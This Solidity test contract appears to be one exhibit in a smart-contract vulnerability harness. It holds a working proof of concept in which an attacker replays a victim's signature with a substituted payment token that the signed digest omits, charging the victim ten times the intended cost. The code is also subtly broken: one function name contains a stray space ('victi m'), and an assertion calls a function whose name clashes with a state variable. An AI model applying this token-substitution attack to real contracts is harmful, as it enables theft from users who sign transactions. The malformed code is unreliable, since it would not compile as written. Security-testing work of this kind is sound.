// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L10_r2 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    string private constant BASE64 = "eyJ0eXBlIjoiREEifQ==";
    string private constant URL = "https://example.com";

    address private victim;
    address private attacker;
    MockERC20 private token2;

    function exploit() internal override {
        victim = vm.addr(PK);
        attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setupPayments();
        _measureToken(address(token2));

        mockToken.mint(victim, 1000e18);
        token2.mint(victim, 2000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        token2.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        bytes32 pid = keccak256("attack");
        bytes memory sig = _sign(pid);

        // Victim signed intent to pay with mockToken (cost 100e18).
        // Attacker substitutes token2 (cost 1000e18) since tokenAddress is not in the digest.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, BASE64, address(0), URL, address(token2), sig);

        // Victim was charged 1000e18 of token2 instead of the intended 100e18 of mockToken.
        assertEq(token2.balanceOf(victim()), 1000e18, "victim should have been charged 1000e18");
        assertEq(mockToken.balanceOf(victim), 1000e18, "mockToken should be untouched");
    }

    function victi m() private view returns (address) {
        return victim;
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        token2 = new MockERC20();
        blueprint.addPaymentAddress(address(token2));
        blueprint.setCreateAgentTokenCost(address(token2), 1000e18);
    }

    function _sign(bytes32 projectId) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, BASE64, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
